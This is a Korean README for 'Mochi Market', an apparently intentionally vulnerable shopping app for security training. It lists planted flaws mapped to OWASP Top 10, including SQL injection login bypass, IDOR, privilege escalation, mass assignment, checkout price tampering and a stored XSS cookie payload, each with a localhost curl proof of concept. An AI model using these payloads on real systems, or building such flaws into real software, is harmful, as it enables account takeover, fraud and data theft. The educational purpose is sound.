# 🐞 의도적으로 심어둔 취약점 목록 (Mochi Market)

> ⚠️ 이 애플리케이션은 **보안 교육 / 진단도구 시연용**으로 일부러 취약하게 만든 것입니다.
> 절대 실제 서비스에 사용하지 마세요. 폐쇄망 / Docker 환경에서만 사용하세요.

기본 시드 계정:

| username | password | role  | balance |
|----------|----------|-------|---------|
| kim      | kim1234  | user  | 30,000  |
| lee      | lee1234  | user  | 52,000  |
| admin    | admin!@# | admin | 999,999 |

세션 토큰은 예측 가능하게 `"<username>-token"` 형태입니다. (예: `session=kim-token`)

아래 PoC는 백엔드가 `http://localhost:9001` 에서 동작한다고 가정합니다.

---

## 1. SQL Injection — 로그인 우회 (A03: Injection)
`POST /api/auth/login` 에서 입력값을 쿼리에 문자열로 직접 연결합니다.

```bash
curl -X POST localhost:9001/api/auth/login -H 'Content-Type: application/json' \
  -d '{"username":"admin'"'"'--","password":"anything"}'
# -> admin 계정으로 로그인 성공 (비밀번호 검사 우회)
```
`GET /api/products?q=` 의 검색어도 동일하게 인젝션 가능합니다.

## 2. Broken Access Control — IDOR (A01)
- `GET /api/profile?user_id=2` : 로그인만 하면 **남의 프로필**(이메일·비번 포함) 조회
- `GET /api/users/{id}` : 임의 사용자 전체 레코드 조회
- `GET /api/orders/{id}` : 남의 주문 내역 조회
- `DELETE /api/cart/{item_id}` : 소유자 검사 없이 남의 장바구니 항목 삭제

```bash
curl --cookie "session=kim-token" "localhost:9001/api/profile?user_id=2"
```

## 3. Broken Access Control — 권한 상승 (A01)
일반 사용자가 관리자 전용 화면에 접근 가능 (role 검사 없음).

```bash
curl --cookie "session=kim-token" localhost:9001/api/admin/users
curl --cookie "session=kim-token" localhost:9001/api/admin/dashboard
```

## 4. Mass Assignment — 회원가입 시 권한/잔액 조작 (A08)
`POST /api/auth/signup` 가 `role`, `balance` 필드를 그대로 신뢰합니다.

```bash
curl -X POST localhost:9001/api/auth/signup -H 'Content-Type: application/json' \
  -d '{"username":"hacker","password":"1234","role":"admin","balance":99999999}'
# -> 관리자 권한 + 거의 무한 잔액 계정 생성
```
프론트엔드 회원가입 화면의 "고급 옵션"에서도 동일하게 시도할 수 있습니다.

## 5. Price Manipulation / 결제 우회 (A04: Insecure Design)
`POST /api/checkout` 가 클라이언트가 보낸 `total` 을 그대로 신뢰합니다. 실제 결제 없이
`status: paid` 처리되고, 잔액 한도/음수 검사도 없습니다.

```bash
# 18,000원짜리를 1원에 결제
curl -X POST localhost:9001/api/checkout --cookie "session=kim-token" \
  -H 'Content-Type: application/json' -d '{"total":1,"items":[{"id":1,"qty":1}]}'
```
또한 장바구니 수량에 음수를 넣어 합계를 음수로 만들 수도 있습니다.

## 6. Stored XSS — 상품 리뷰 (A03)
리뷰 내용이 이스케이프 없이 저장되고, 프론트에서 `dangerouslySetInnerHTML` 로 그대로 렌더됩니다.

```bash
curl -X POST localhost:9001/api/products/1/reviews --cookie "session=kim-token" \
  -H 'Content-Type: application/json' \
  -d '{"content":"<img src=x onerror=alert(document.cookie)>"}'
```

## 7. 민감정보 노출 (A02 / A05)
- `GET /api/auth/me`, `/api/admin/users`, `/api/users/{id}` 가 **평문 비밀번호**와 세션 토큰을 반환
- SQL 오류 시 쿼리 원문과 예외 메시지를 응답에 노출 (verbose error)
- 세션 쿠키가 `HttpOnly=false` 라 JS(=XSS)로 탈취 가능

## 8. 취약한 인증/세션 (A07)
- 비밀번호 평문 저장
- 예측 가능한 세션 토큰(`<username>-token`), 만료 없음
- CSRF 보호 없음 + 모든 Origin 허용(CORS `allow_credentials=true`)

---

### OWASP Top 10 매핑 요약
| OWASP 2021 | 항목 |
|---|---|
| A01 Broken Access Control | IDOR, 권한 상승, 장바구니 삭제 |
| A02 Cryptographic Failures | 평문 비밀번호, 토큰 노출 |
| A03 Injection | SQLi(로그인/검색), 저장형 XSS |
| A04 Insecure Design | 결제 우회, 가격 조작 |
| A05 Security Misconfiguration | 와일드카드 CORS, verbose error |
| A07 Auth Failures | 약한 세션/토큰 |
| A08 Data Integrity Failures | Mass assignment |
